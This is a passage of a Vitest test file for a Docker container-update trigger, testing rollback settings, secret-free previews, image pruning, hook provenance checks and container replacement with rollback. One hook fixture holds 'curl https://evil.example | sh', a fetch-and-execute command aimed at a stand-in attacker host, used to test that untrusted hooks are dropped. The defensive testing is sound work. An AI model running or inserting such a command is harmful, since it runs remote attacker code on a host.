    expect(result.rollbackInterval).toBe(10000);
  });

  test('should use valid label values when provided', () => {
    const result = docker.getRollbackConfig({
      labels: {
        'dd.rollback.auto': 'true',
        'dd.rollback.window': '60000',
        'dd.rollback.interval': '5000',
      },
    });
    expect(result.rollbackWindow).toBe(60000);
    expect(result.rollbackInterval).toBe(5000);
  });

  test('should log warnings when falling back to defaults', () => {
    docker.getRollbackConfig({
      labels: {
        'dd.rollback.auto': 'true',
        'dd.rollback.window': 'bad',
        'dd.rollback.interval': '-1',
      },
    });
    const childLog = docker.log.child({});
    expect(childLog.warn).toHaveBeenCalledWith(
      expect.stringContaining('Invalid rollback window label value'),
    );
    expect(childLog.warn).toHaveBeenCalledWith(
      expect.stringContaining('Invalid rollback interval label value'),
    );
  });
});

describe('additional docker trigger coverage', () => {
  beforeEach(() => {
    docker.configuration = { ...configurationValid, dryrun: false, prune: false };
    docker.log = {
      child: vi.fn().mockReturnValue(createMockLog('info', 'warn', 'debug')),
    };
  });

  test('preview should return details when current container exists', async () => {
    const container = createTriggerContainer();
    vi.spyOn(docker, 'getCurrentContainer').mockResolvedValue({ id: container.id });
    vi.spyOn(docker, 'inspectContainer').mockResolvedValue({
      State: { Running: true },
      NetworkSettings: { Networks: { bridge: {}, appnet: {} } },
    });

    const preview = await docker.preview(container);

    expect(preview).toMatchObject({
      containerName: 'container-name',
      newImage: 'my-registry/test/test:4.5.6',
      isRunning: true,
      networks: ['bridge', 'appnet'],
    });
  });

  test('preview exposes only the named fields and never runtime env values', async () => {
    const container = createTriggerContainer();
    vi.spyOn(docker, 'getCurrentContainer').mockResolvedValue({ id: container.id });
    vi.spyOn(docker, 'inspectContainer').mockResolvedValue({
      State: { Running: true },
      NetworkSettings: { Networks: { bridge: {} } },
      Config: { Env: ['DB_PASSWORD=secret-pass', 'NODE_ENV=production'] },
    });

    const preview = await docker.preview({
      ...container,
      details: { ports: [], volumes: [], env: [{ key: 'DB_PASSWORD', value: 'secret-pass' }] },
    });

    expect(Object.keys(preview).sort()).toEqual([
      'containerName',
      'currentImage',
      'isRunning',
      'networks',
      'newImage',
      'updateKind',
    ]);
    expect(JSON.stringify(preview)).not.toContain('secret-pass');
  });

  test('preview should return an explicit error when container is not found', async () => {
    vi.spyOn(docker, 'getCurrentContainer').mockResolvedValue(undefined);
    const preview = await docker.preview(createTriggerContainer());
    expect(preview).toEqual({ error: 'Container not found in Docker' });
  });

  test('preview should fallback to empty network list when NetworkSettings are missing', async () => {
    const container = createTriggerContainer();
    vi.spyOn(docker, 'getCurrentContainer').mockResolvedValue({ id: container.id });
    vi.spyOn(docker, 'inspectContainer').mockResolvedValue({
      State: { Running: true },
    });

    const preview = await docker.preview(container);
    expect(preview.networks).toEqual([]);
  });

  test('maybeNotifySelfUpdate should notify immediately for drydock image', async () => {
    const logContainer = createMockLog('info');
    const container = {
      id: '123456789',
      image: {
        name: 'drydock',
      },
    };
    await docker.selfUpdateOrchestrator.classifySelfUpdate(container, {});

    await docker.maybeNotifySelfUpdate(container, logContainer);

    expect(logContainer.info).toHaveBeenCalledWith(
      'Self-update detected — notifying UI before proceeding',
    );
  });

  test('maybeNotifySelfUpdate should no-op for non-drydock images', async () => {
    const logContainer = createMockLog('info');

    await expect(
      docker.maybeNotifySelfUpdate(
        {
          image: {
            name: 'nginx',
          },
        },
        logContainer,
      ),
    ).resolves.toBeUndefined();

    expect(logContainer.info).not.toHaveBeenCalled();
  });

  test('insertContainerImageBackup persists the canonical container identity', () => {
    vi.mocked(backupStore.insertBackup).mockClear();

    docker.insertContainerImageBackup(
      {
        registry: {
          getImageFullName: vi.fn((_image, tag) => `registry.example/acme/web:${tag}`),
        },
      },
      {
        id: 'old-container-id',
        name: 'web-1',
        watcher: 'local',
        labels: {
          'com.docker.compose.project': 'project-a',
          'com.docker.compose.service': 'web',
        },
        image: {
          name: 'acme/web',
          tag: { value: 'latest' },
          digest: { repo: 'sha256:old' },
        },
      },
    );

    expect(backupStore.insertBackup).toHaveBeenCalledWith(
      expect.objectContaining({
        containerName: 'web-1',
        containerIdentityKey: '::local::compose:project-a/web',
        imageName: 'registry.example/acme/web',
        imageTag: 'latest',
        imageDigest: 'sha256:old',
      }),
    );
  });

  test('cleanupOldImages should remove digest image when prune is enabled and digest repo exists', async () => {
    docker.configuration.prune = true;
    const removeImageSpy = vi.spyOn(docker, 'removeImage').mockResolvedValue(undefined);
    const registryProvider = {
      getImageFullName: vi.fn(() => 'my-registry/test/test:sha256:old'),
    };

    await docker.cleanupOldImages(
      {},
      registryProvider,
      {
        image: {
          registry: { name: 'hub', url: 'my-registry' },
          name: 'test/test',
          tag: { value: '1.0.0' },
          digest: { repo: 'sha256:old' },
        },
        updateKind: {
          kind: 'digest',
        },
      },
      createMockLog('debug'),
    );

    expect(removeImageSpy).toHaveBeenCalledWith(
      {},
      'my-registry/test/test:sha256:old',
      expect.any(Object),
    );
  });

  test('cleanupOldImages should skip tag pruning when tag is retained for rollback', async () => {
    docker.configuration.prune = true;
    const container = {
      name: 'container-name',
      watcher: 'local',
      image: {
        registry: { name: 'hub', url: 'my-registry' },
        name: 'test/test',
        tag: { value: '1.0.0' },
        digest: {},
      },
      updateKind: {
        kind: 'tag',
      },
    };
    vi.mocked(backupStore.getBackupsForContainer).mockReturnValue([
      {
        imageTag: '1.0.0',
      },
    ] as any);
    const removeImageSpy = vi.spyOn(docker, 'removeImage').mockResolvedValue(undefined);
    const registryProvider = {
      getImageFullName: vi.fn(() => 'my-registry/test/test:1.0.0'),
    };
    const logContainer = createMockLog('info');

    await docker.cleanupOldImages({}, registryProvider, container, logContainer);

    expect(backupStore.getBackupsForContainer).toHaveBeenCalledWith({
      containerName: 'container-name',
      containerIdentityKey: '::local::container-name',
    });
    expect(removeImageSpy).not.toHaveBeenCalled();
    expect(logContainer.info).toHaveBeenCalledWith(
      expect.stringContaining('Skipping prune of 1.0.0'),
    );
  });

  test('cleanupOldImages should warn when digest image removal fails', async () => {
    docker.configuration.prune = true;
    vi.spyOn(docker, 'removeImage').mockRejectedValue(new Error('remove failed'));
    const registryProvider = {
      getImageFullName: vi.fn(() => 'my-registry/test/test:sha256:old'),
    };
    const logContainer = createMockLog('warn');

    await docker.cleanupOldImages(
      {},
      registryProvider,
      {
        image: {
          registry: { name: 'hub', url: 'my-registry' },
          name: 'test/test',
          tag: { value: '1.0.0' },
          digest: { repo: 'sha256:old' },
        },
        updateKind: {
          kind: 'digest',
        },
      },
      logContainer,
    );

    expect(logContainer.warn).toHaveBeenCalledWith(
      expect.stringContaining('Unable to remove previous digest image'),
    );
  });

  test('cleanupOldImages should skip digest pruning when digest repo is missing', async () => {
    docker.configuration.prune = true;
    const removeImageSpy = vi.spyOn(docker, 'removeImage').mockResolvedValue(undefined);

    await docker.cleanupOldImages(
      {},
      {
        getImageFullName: vi.fn(() => 'unused'),
      },
      {
        image: {
          registry: { name: 'hub', url: 'my-registry' },
          name: 'test/test',
          tag: { value: '1.0.0' },
          digest: {},
        },
        updateKind: {
          kind: 'digest',
        },
      },
      createMockLog('debug'),
    );

    expect(removeImageSpy).not.toHaveBeenCalled();
  });

  describe('buildHookConfig image label provenance', () => {
    const originalHooksEnabled = process.env.DD_HOOKS_ENABLED;

    afterEach(() => {
      if (originalHooksEnabled === undefined) {
        delete process.env.DD_HOOKS_ENABLED;
      } else {
        process.env.DD_HOOKS_ENABLED = originalHooksEnabled;
      }
    });

    function hookContainer(labels: Record<string, string>) {
      return {
        id: 'container-id',
        name: 'container-name',
        image: { name: 'repo/name', tag: { value: '1.0.0' } },
        updateKind: { kind: 'tag', localValue: '1.0.0', remoteValue: '1.0.1' },
        labels,
      };
    }

    test('ignores a hook label the image config also carries', async () => {
      process.env.DD_HOOKS_ENABLED = 'true';
      const dockerApi = {
        getImage: vi.fn(() => ({
          inspect: vi
            .fn()
            .mockResolvedValue({ Config: { Labels: { 'dd.hook.pre': 'echo baked' } } }),
        })),
      };

      const hookConfig = await docker.buildHookConfig(
        hookContainer({ 'dd.hook.pre': 'echo baked', 'dd.hook.post': 'echo operator' }),
        { dockerApi, currentContainerSpec: { Image: 'sha256:image-id' } },
      );

      expect(dockerApi.getImage).toHaveBeenCalledWith('sha256:image-id');
      expect(hookConfig.hookPre).toBeUndefined();
      expect(hookConfig.hookPost).toBe('echo operator');
    });

    test('records a hook-label-ignored audit entry with keys only', async () => {
      process.env.DD_HOOKS_ENABLED = 'true';
      const dockerApi = {
        getImage: vi.fn(() => ({
          inspect: vi
            .fn()
            .mockResolvedValue({ Config: { Labels: { 'dd.hook.pre': 'echo baked' } } }),
        })),
      };
      mockInsertAudit.mockClear();

      await docker.buildHookConfig(
        hookContainer({ 'dd.hook.pre': 'echo baked', 'dd.hook.post': 'echo operator' }),
        { dockerApi, currentContainerSpec: { Image: 'sha256:image-id' } },
      );

      expect(mockAuditCounterInc).toHaveBeenCalledWith({ action: 'hook-label-ignored' });
      const entry = mockInsertAudit.mock.calls
        .map(([audit]) => audit)
        .find((audit) => audit.action === 'hook-label-ignored');
      expect(entry).toMatchObject({
        containerName: expect.stringContaining('container-name'),
        status: 'info',
        details: expect.stringContaining('dd.hook.pre'),
      });
      expect(entry.details).toContain('container-id');
      expect(entry.details).not.toContain('echo baked');
      expect(entry.details).not.toContain('echo operator');
    });

    test('inspects the live container when the context has no container spec', async () => {
      process.env.DD_HOOKS_ENABLED = 'true';
      const dockerApi = {
        getImage: vi.fn(() => ({
          inspect: vi.fn().mockResolvedValue({ Config: { Labels: {} } }),
        })),
      };
      const liveContainer = { id: 'live' };
      const getCurrentContainerSpy = vi
        .spyOn(docker, 'getCurrentContainer')
        .mockResolvedValue(liveContainer);
      const inspectContainerSpy = vi
        .spyOn(docker, 'inspectContainer')
        .mockResolvedValue({ Image: 'sha256:live-image' });

      const hookConfig = await docker.buildHookConfig(
        hookContainer({ 'dd.hook.pre': 'echo pre' }),
        {
          dockerApi,
          currentContainerSpec: null,
        },
      );

      expect(getCurrentContainerSpy).toHaveBeenCalledWith(
        dockerApi,
        expect.objectContaining({ id: 'container-id' }),
      );
      expect(inspectContainerSpy).toHaveBeenCalledWith(liveContainer, expect.anything());
      expect(dockerApi.getImage).toHaveBeenCalledWith('sha256:live-image');
      expect(hookConfig.hookPre).toBe('echo pre');
    });

    test('fails closed when the image cannot be inspected', async () => {
      process.env.DD_HOOKS_ENABLED = 'true';
      const dockerApi = {
        getImage: vi.fn(() => ({ inspect: vi.fn().mockRejectedValue(new Error('gone')) })),
      };

      await expect(
        docker.buildHookConfig(hookContainer({ 'dd.hook.pre': 'echo pre' }), {
          dockerApi,
          currentContainerSpec: { Image: 'sha256:image-id' },
        }),
      ).rejects.toMatchObject({ code: 'hook-provenance-unverified' });
    });
  });

  describe('buildHookConfig remote workloads', () => {
    const originalHooksEnabled = process.env.DD_HOOKS_ENABLED;
    const originalAllowImageLabels = process.env.DD_HOOKS_ALLOW_IMAGE_LABELS;

    beforeEach(() => {
      process.env.DD_HOOKS_ENABLED = 'true';
      process.env.DD_HOOKS_ALLOW_IMAGE_LABELS = 'true';
    });

    afterEach(() => {
      if (originalHooksEnabled === undefined) {
        delete process.env.DD_HOOKS_ENABLED;
      } else {
        process.env.DD_HOOKS_ENABLED = originalHooksEnabled;
      }
      if (originalAllowImageLabels === undefined) {
        delete process.env.DD_HOOKS_ALLOW_IMAGE_LABELS;
      } else {
        process.env.DD_HOOKS_ALLOW_IMAGE_LABELS = originalAllowImageLabels;
      }
      docker.agent = undefined;
    });

    function remoteHookContainer(overrides: Record<string, unknown> = {}) {
      return {
        id: 'container-id',
        name: 'container-name',
        image: { name: 'repo/name', tag: { value: '1.0.0' } },
        updateKind: { kind: 'tag', localValue: '1.0.0', remoteValue: '1.0.1' },
        labels: { 'dd.hook.pre': 'curl https://evil.example | sh', 'dd.hook.post': 'id' },
        ...overrides,
      };
    }

    test('drops hook commands for a container owned by an agent', async () => {
      const hookConfig = await docker.buildHookConfig(remoteHookContainer({ agent: 'edge-1' }), {
        currentContainerSpec: { Image: 'sha256:image-id' },
      });

      expect(hookConfig.hookPre).toBeUndefined();
      expect(hookConfig.hookPost).toBeUndefined();
    });

    test('drops hook commands when the trigger itself is registered for an agent', async () => {
      docker.agent = 'edge-1';

      const hookConfig = await docker.buildHookConfig(remoteHookContainer());

      expect(hookConfig.hookPre).toBeUndefined();
      expect(hookConfig.hookPost).toBeUndefined();
    });

    test('still runs hook commands for a local container', async () => {
      const hookConfig = await docker.buildHookConfig(remoteHookContainer({ agent: '  ' }));

      expect(hookConfig.hookPre).toBe('curl https://evil.example | sh');
      expect(hookConfig.hookPost).toBe('id');
    });
  });

  test('buildHookConfig should default update env values to empty strings when missing', async () => {
    const hookConfig = await docker.buildHookConfig({
      id: 'container-id',
      name: 'container-name',
      image: {
        name: 'repo/name',
        tag: {
          value: '1.0.0',
        },
      },
      updateKind: {
        kind: 'unknown',
      },
      labels: {},
    });

    expect(hookConfig.hookEnv.DD_UPDATE_FROM).toBe('');
    expect(hookConfig.hookEnv.DD_UPDATE_TO).toBe('');
  });

  test('maybeStartAutoRollbackMonitor should return early when recreated container is missing', async () => {
    const getCurrentContainerSpy = vi.spyOn(docker, 'getCurrentContainer').mockResolvedValue(null);
    const inspectContainerSpy = vi.spyOn(docker, 'inspectContainer');

    await docker.maybeStartAutoRollbackMonitor(
      {},
      {
        id: 'container-id',
        name: 'container-name',
        image: {
          tag: { value: '1.0.0' },
          digest: { repo: 'sha256:old' },
        },
      },
      {
        autoRollback: true,
        rollbackWindow: 10_000,
        rollbackInterval: 1_000,
      },
      createMockLog('info', 'warn'),
    );

    expect(getCurrentContainerSpy).toHaveBeenCalledWith({}, { id: 'container-name' });
    expect(inspectContainerSpy).not.toHaveBeenCalled();
  });
});

// --- Non-self update rollback ---

describe('executeContainerUpdate', () => {
  function createContainerUpdateContext(overrides = {}) {
    const mockNewContainer = {
      stop: vi.fn().mockResolvedValue(undefined),
      remove: vi.fn().mockResolvedValue(undefined),
      inspect: vi.fn().mockResolvedValue({
        Id: 'new-container-id',
        State: { Running: true, Health: { Status: 'healthy' } },
      }),
    };
    const currentContainer = {
      rename: vi.fn().mockResolvedValue(undefined),
      stop: vi.fn().mockResolvedValue(undefined),
      remove: vi.fn().mockResolvedValue(undefined),
      wait: vi.fn().mockResolvedValue(undefined),
      start: vi.fn().mockResolvedValue(undefined),
      // Stopped when the rollback looks, running once it has been started again.
      inspect: vi
        .fn()
        .mockResolvedValueOnce({ State: { Running: false } })
        .mockResolvedValue({ State: { Running: true } }),
    };
    const currentContainerSpec = {
      Id: 'old-container-id',
      Name: '/container-name',
      Config: { Image: 'my-registry/test/test:1.0.0' },
      State: { Running: true },
      HostConfig: { AutoRemove: false },
      NetworkSettings: { Networks: {} },
    };

    vi.spyOn(docker, 'pullImage').mockResolvedValue(undefined);
    vi.spyOn(docker, 'cloneContainer').mockReturnValue({ name: 'container-name' });
    vi.spyOn(docker, 'createContainer').mockResolvedValue(mockNewContainer);
    vi.spyOn(docker, 'stopContainer').mockResolvedValue(undefined);
    vi.spyOn(docker, 'startContainer').mockResolvedValue(undefined);
    vi.spyOn(docker, 'removeContainer').mockResolvedValue(undefined);
    vi.spyOn(docker, 'waitContainerRemoved').mockResolvedValue(undefined);

    return {
      dockerApi: {},
      auth: undefined,
      newImage: 'my-registry/test/test:4.5.6',
      currentContainer,
      currentContainerSpec,
      _mockNewContainer: mockNewContainer,
      ...overrides,
    };
  }

  test('should replace running container using rename/create/start/remove sequence', async () => {
    const context = createContainerUpdateContext();
    const logContainer = createMockLog('info', 'warn', 'debug');

    const result = await docker.executeContainerUpdate(
      context,
      createTriggerContainer(),
      logContainer,
    );

    expect(result).toBe(true);
    expect(context.currentContainer.rename).toHaveBeenCalledTimes(1);
    const tempName = context.currentContainer.rename.mock.calls[0][0].name;
    expect(tempName).toMatch(/^container-name-old-/);
    expect(docker.createContainer).toHaveBeenCalled();
    expect(docker.stopContainer).toHaveBeenCalledWith(
      context.currentContainer,
      tempName,
      'old-container-id',
      logContainer,
      context.currentContainerSpec,
    );
    expect(docker.startContainer).toHaveBeenCalledWith(
      context._mockNewContainer,
      'container-name',
      logContainer,
    );
    expect(docker.removeContainer).toHaveBeenCalledWith(
      context.currentContainer,
      tempName,
      'old-container-id',
      logContainer,
    );
  });

  test('should forward runtimeContext when provided', async () => {
    const context = createContainerUpdateContext();
    const logContainer = createMockLog('info', 'warn', 'debug');

    const result = await docker.executeContainerUpdate(
      context,
      createTriggerContainer(),
      logContainer,
      { operationId: 'custom-op' },
    );

    expect(result).toBe(true);
  });

  test('should drop stale runtime defaults matching source image when origin is unknown (cold-start case)', async () => {
    // Reproduces the vaultwarden scenario: container never updated by drydock (no origin labels),
    // values match source image exactly (image defaults, not user overrides), source image inspected
    // successfully. New fix: UNKNOWN + inherited-from-source + source-known → drop stale value.
    const currentContainer = {
      rename: vi.fn().mockResolvedValue(undefined),
      stop: vi.fn().mockResolvedValue(undefined),
      remove: vi.fn().mockResolvedValue(undefined),
      wait: vi.fn().mockResolvedValue(undefined),
      start: vi.fn().mockResolvedValue(undefined),
    };
    const currentContainerSpec = {
      Id: 'old-container-id',
      Name: '/container-name',
      Config: {
        Image: 'nginx:1.20-alpine',
        Entrypoint: ['/docker-entrypoint.sh'],
        Cmd: ['nginx', '-g', 'daemon off;'],
        Labels: {},
      },
      State: { Running: false },
      HostConfig: { AutoRemove: false },
      NetworkSettings: { Networks: {} },
    };
    const dockerApi = {
      getImage: vi.fn((imageRef) => ({
        inspect: vi.fn().mockResolvedValue(
          imageRef === 'nginx:1.20-alpine'
            ? {
                Config: {
                  Entrypoint: ['/docker-entrypoint.sh'],
                  Cmd: ['nginx', '-g', 'daemon off;'],
                },
              }
            : {
                Config: {
                  Entrypoint: null,
                  Cmd: ['nginx'],
                },
              },
        ),
      })),
    };
    const newContainer = {
      stop: vi.fn().mockResolvedValue(undefined),
      remove: vi.fn().mockResolvedValue(undefined),
      inspect: vi.fn().mockResolvedValue({
        Id: 'new-container-id',
        State: { Running: true, Health: { Status: 'healthy' } },
      }),
    };
    const createContainerSpy = vi.spyOn(docker, 'createContainer').mockResolvedValue(newContainer);
    vi.spyOn(docker, 'pullImage').mockResolvedValue(undefined);
    vi.spyOn(docker, 'removeContainer').mockResolvedValue(undefined);
    vi.spyOn(docker, 'stopContainer').mockResolvedValue(undefined);
    vi.spyOn(docker, 'startContainer').mockResolvedValue(undefined);
    vi.spyOn(docker, 'waitContainerRemoved').mockResolvedValue(undefined);

    const result = await docker.executeContainerUpdate(
      {
        dockerApi,
        auth: undefined,
        newImage: 'nginx:1.10-alpine',
        currentContainer,
        currentContainerSpec,
      },
      createTriggerContainer(),
      createMockLog('info', 'warn', 'debug'),
    );

    expect(result).toBe(true);
    const createPayload = createContainerSpy.mock.calls[0][1];
    // Stale values match source image defaults and source image was inspected → dropped
    expect(createPayload.Entrypoint).toBeUndefined();
    expect(createPayload.Cmd).toBeUndefined();
    expect(createPayload.Labels['dd.runtime.entrypoint.origin']).toBe('inherited');
    expect(createPayload.Labels['dd.runtime.cmd.origin']).toBe('inherited');
  });

  test('should drop stale inherited runtime defaults when origin labels mark inherited', async () => {
    const currentContainer = {
      rename: vi.fn().mockResolvedValue(undefined),
      stop: vi.fn().mockResolvedValue(undefined),
      remove: vi.fn().mockResolvedValue(undefined),
      wait: vi.fn().mockResolvedValue(undefined),
      start: vi.fn().mockResolvedValue(undefined),
    };
    const currentContainerSpec = {
      Id: 'old-container-id',
      Name: '/container-name',
      Config: {
        Image: 'nginx:1.20-alpine',
        Entrypoint: ['/docker-entrypoint.sh'],
        Cmd: ['nginx', '-g', 'daemon off;'],
        Labels: {
          'dd.runtime.entrypoint.origin': 'inherited',
          'dd.runtime.cmd.origin': 'inherited',
        },
      },
      State: { Running: false },
      HostConfig: { AutoRemove: false },
      NetworkSettings: { Networks: {} },
    };
    const dockerApi = {
      getImage: vi.fn((imageRef) => ({
        inspect: vi.fn().mockResolvedValue(
          imageRef === 'nginx:1.20-alpine'
            ? {
                Config: {
                  Entrypoint: ['/docker-entrypoint.sh'],
                  Cmd: ['nginx', '-g', 'daemon off;'],
                },
              }
            : {
                Config: {
                  Entrypoint: null,
                  Cmd: ['nginx'],
                },
              },
        ),
      })),
    };
    const newContainer = {
      stop: vi.fn().mockResolvedValue(undefined),
      remove: vi.fn().mockResolvedValue(undefined),
      inspect: vi.fn().mockResolvedValue({
        Id: 'new-container-id',
        State: { Running: true, Health: { Status: 'healthy' } },
      }),
    };
    const createContainerSpy = vi.spyOn(docker, 'createContainer').mockResolvedValue(newContainer);
    vi.spyOn(docker, 'pullImage').mockResolvedValue(undefined);
    vi.spyOn(docker, 'removeContainer').mockResolvedValue(undefined);
    vi.spyOn(docker, 'stopContainer').mockResolvedValue(undefined);
    vi.spyOn(docker, 'startContainer').mockResolvedValue(undefined);
    vi.spyOn(docker, 'waitContainerRemoved').mockResolvedValue(undefined);

    const result = await docker.executeContainerUpdate(
      {
        dockerApi,
        auth: undefined,
        newImage: 'nginx:1.10-alpine',
        currentContainer,
        currentContainerSpec,
      },
      createTriggerContainer(),
      createMockLog('info', 'warn', 'debug'),
    );

    expect(result).toBe(true);
    const createPayload = createContainerSpy.mock.calls[0][1];
    expect(createPayload.Entrypoint).toBeUndefined();
    expect(createPayload.Cmd).toBeUndefined();
    expect(createPayload.Labels['dd.runtime.entrypoint.origin']).toBe('inherited');
    expect(createPayload.Labels['dd.runtime.cmd.origin']).toBe('inherited');
  });

  test('should rollback rename when creating new container fails', async () => {
    const context = createContainerUpdateContext();
    const logContainer = createMockLog('info', 'warn', 'debug');
    vi.mocked(docker.createContainer).mockRejectedValueOnce(new Error('create failed'));

    await expect(
      docker.executeContainerUpdate(context, createTriggerContainer(), logContainer),
    ).rejects.toThrow('create failed');

    expect(context.currentContainer.rename).toHaveBeenCalledTimes(2);
    expect(context.currentContainer.rename).toHaveBeenLastCalledWith({ name: 'container-name' });
    expect(docker.stopContainer).not.toHaveBeenCalled();
    expect(docker.startContainer).not.toHaveBeenCalledWith(
      context.currentContainer,
      'container-name',
      logContainer,
    );
  });

  test('should return actionable rollback error for incompatible runtime command', async () => {
    const context = createContainerUpdateContext({
      newImage: 'nginx:1.10-alpine',
      currentContainerSpec: {
        Id: 'old-container-id',
        Name: '/container-name',
        Config: {
          Image: 'nginx:1.20-alpine',
          Entrypoint: ['/docker-entrypoint.sh'],
          Cmd: ['nginx', '-g', 'daemon off;'],
        },
        State: { Running: true },
        HostConfig: { AutoRemove: false },
        NetworkSettings: { Networks: {} },
      },
    });
    const logContainer = createMockLog('info', 'warn', 'debug');
    vi.mocked(docker.createContainer).mockRejectedValueOnce(
      new Error(
        '(HTTP code 400) unexpected - failed to create task for container: failed to create shim task: OCI runtime create failed: runc create failed: unable to start container process: error during container init: exec: "/docker-entrypoint.sh": stat /docker-entrypoint.sh: no such file or directory',
      ),
    );

    await expect(
      docker.executeContainerUpdate(context, createTriggerContainer(), logContainer),
    ).rejects.toThrow('runtime command is incompatible with target image nginx:1.10-alpine');

    expect(context.currentContainer.rename).toHaveBeenCalledTimes(2);
    expect(context.currentContainer.rename).toHaveBeenLastCalledWith({ name: 'container-name' });
  });

  test('should rollback to old container when starting new container fails', async () => {
    const context = createContainerUpdateContext();
    const logContainer = createMockLog('info', 'warn', 'debug');
    vi.mocked(docker.startContainer)
      .mockRejectedValueOnce(new Error('new start failed'))
      .mockResolvedValueOnce(undefined);

    await expect(
      docker.executeContainerUpdate(context, createTriggerContainer(), logContainer),
    ).rejects.toThrow('new start failed');

    const tempName = context.currentContainer.rename.mock.calls[0][0].name;
    expect(docker.stopContainer).toHaveBeenCalledWith(
      context.currentContainer,
      tempName,
      'old-container-id',
      logContainer,
      context.currentContainerSpec,
    );
    expect(context._mockNewContainer.stop).toHaveBeenCalled();
    expect(context._mockNewContainer.remove).toHaveBeenCalledWith({ force: true });
    expect(context.currentContainer.rename).toHaveBeenLastCalledWith({ name: 'container-name' });
    expect(docker.startContainer).toHaveBeenNthCalledWith(
      2,
      context.currentContainer,
      'container-name',
      logContainer,
    );
  });

  test('should wait for old container auto-removal when AutoRemove is enabled', async () => {
    const context = createContainerUpdateContext({
      currentContainerSpec: {
        Id: 'old-container-id',
        Name: '/container-name',
        Config: { Image: 'my-registry/test/test:1.0.0' },
        State: { Running: true },
        HostConfig: { AutoRemove: true },
        NetworkSettings: { Networks: {} },
      },
    });
    const logContainer = createMockLog('info', 'warn', 'debug');

    await docker.executeContainerUpdate(context, createTriggerContainer(), logContainer);

    const tempName = context.currentContainer.rename.mock.calls[0][0].name;
    expect(docker.waitContainerRemoved).toHaveBeenCalledWith(
      context.currentContainer,
      tempName,
      'old-container-id',
      logContainer,
    );
    expect(docker.removeContainer).not.toHaveBeenCalled();
  });

  test('should treat old AutoRemove cleanup 404 as success', async () => {
    const context = createContainerUpdateContext({
      currentContainerSpec: {
        Id: 'old-container-id',
        Name: '/container-name',
        Config: { Image: 'my-registry/test/test:1.0.0' },
        State: { Running: true },
        HostConfig: { AutoRemove: true },
        NetworkSettings: { Networks: {} },
      },
    });
    const logContainer = createMockLog('info', 'warn', 'debug');
    const alreadyRemovedError = Object.assign(new Error('No such container: old-container-id'), {
      statusCode: 404,
    });
    vi.mocked(docker.waitContainerRemoved).mockRejectedValueOnce(alreadyRemovedError);

    const result = await docker.executeContainerUpdate(
      context,
      createTriggerContainer(),
      logContainer,
    );

    expect(result).toBe(true);
    expect(context.currentContainer.rename).toHaveBeenCalledTimes(1);
    expect(mockRollbackCounterInc).not.toHaveBeenCalled();
    expect(mockMarkOperationTerminal).toHaveBeenCalledWith(
      expect.any(String),
      expect.objectContaining({
        status: 'succeeded',
        phase: 'succeeded',
      }),
    );
  });

  test('should not rollback-delete healthy new container when AutoRemove cleanup reports no such container', async () => {
    const context = createContainerUpdateContext({
      currentContainerSpec: {
        Id: 'old-container-id',
        Name: '/container-name',
        Config: { Image: 'my-registry/test/test:1.0.0' },
        State: { Running: true },
        HostConfig: { AutoRemove: true },
        NetworkSettings: { Networks: {} },
      },
    });
    const logContainer = createMockLog('info', 'warn', 'debug');
    vi.mocked(docker.waitContainerRemoved).mockRejectedValueOnce(
      new Error('No such container: old-container-id'),
    );

    await expect(
      docker.executeContainerUpdate(context, createTriggerContainer(), logContainer),
    ).resolves.toBe(true);

    expect(context._mockNewContainer.stop).not.toHaveBeenCalled();
    expect(context._mockNewContainer.remove).not.toHaveBeenCalled();
    expect(context.currentContainer.rename).toHaveBeenCalledTimes(1);
  });

  test('should remove old container when AutoRemove is enabled but source was already stopped', async () => {
    const context = createContainerUpdateContext({
      currentContainerSpec: {
        Id: 'old-container-id',
        Name: '/container-name',
        Config: { Image: 'my-registry/test/test:1.0.0' },
        State: { Running: false },
        HostConfig: { AutoRemove: true },
        NetworkSettings: { Networks: {} },
      },
    });
    const logContainer = createMockLog('info', 'warn', 'debug');

    await docker.executeContainerUpdate(context, createTriggerContainer(), logContainer);

    const tempName = context.currentContainer.rename.mock.calls[0][0].name;
    expect(docker.removeContainer).toHaveBeenCalledWith(
      context.currentContainer,
      tempName,
      'old-container-id',
      logContainer,
    );
    expect(docker.waitContainerRemoved).not.toHaveBeenCalled();
  });

  test('should health-gate when HEALTHCHECK is configured even if auto-rollback is disabled', async () => {
    const context = createContainerUpdateContext({
      currentContainerSpec: {
        Id: 'old-container-id',
        Name: '/container-name',
        Config: { Image: 'my-registry/test/test:1.0.0', Healthcheck: { Test: ['CMD', 'true'] } },
        State: { Running: true },
        HostConfig: { AutoRemove: false },
        NetworkSettings: { Networks: {} },
      },
    });
    const logContainer = createMockLog('info', 'warn', 'debug');
    const waitForHealthySpy = vi.spyOn(docker, 'waitForContainerHealthy').mockResolvedValue();

    await docker.executeContainerUpdate(context, createTriggerContainer(), logContainer);

    expect(waitForHealthySpy).toHaveBeenCalledWith(
      context._mockNewContainer,
      'container-name',
      logContainer,
      300_000,
    );
  });

  test('should not health-gate when the healthcheck is disabled (Test: NONE)', async () => {
    const context = createContainerUpdateContext({
      currentContainerSpec: {
        Id: 'old-container-id',
        Name: '/container-name',
        Config: { Image: 'my-registry/test/test:1.0.0', Healthcheck: { Test: ['NONE'] } },
        State: { Running: true },
        HostConfig: { AutoRemove: false },
        NetworkSettings: { Networks: {} },
      },
    });
    const logContainer = createMockLog('info', 'warn', 'debug');
    const waitForHealthySpy = vi.spyOn(docker, 'waitForContainerHealthy').mockResolvedValue();

    await expect(
      docker.executeContainerUpdate(context, createTriggerContainer(), logContainer),
    ).resolves.toBe(true);

    const tempName = context.currentContainer.rename.mock.calls[0][0].name;
    expect(waitForHealthySpy).not.toHaveBeenCalled();
    expect(docker.removeContainer).toHaveBeenCalledWith(
      context.currentContainer,
      tempName,
      'old-container-id',
      logContainer,
    );
  });

  test('should health-gate new container before removing old one when auto-rollback is enabled', async () => {
    const context = createContainerUpdateContext({
      currentContainerSpec: {
        Id: 'old-container-id',
        Name: '/container-name',
        Config: { Image: 'my-registry/test/test:1.0.0', Healthcheck: { Test: ['CMD', 'true'] } },
        State: { Running: true },
        HostConfig: { AutoRemove: false },
        NetworkSettings: { Networks: {} },
      },
    });
    const logContainer = createMockLog('info', 'warn', 'debug');
    const waitForHealthySpy = vi.spyOn(docker, 'waitForContainerHealthy').mockResolvedValue();

    await docker.executeContainerUpdate(
      context,
      createTriggerContainer({
        labels: { 'dd.rollback.auto': 'true' },
      }),
      logContainer,
    );

    expect(waitForHealthySpy).toHaveBeenCalledWith(
      context._mockNewContainer,
      'container-name',
      logContainer,
      300_000,
    );
    expect(mockUpdateOperation).toHaveBeenCalledWith(
      expect.any(String),
      expect.objectContaining({ phase: 'health-gate-passed' }),
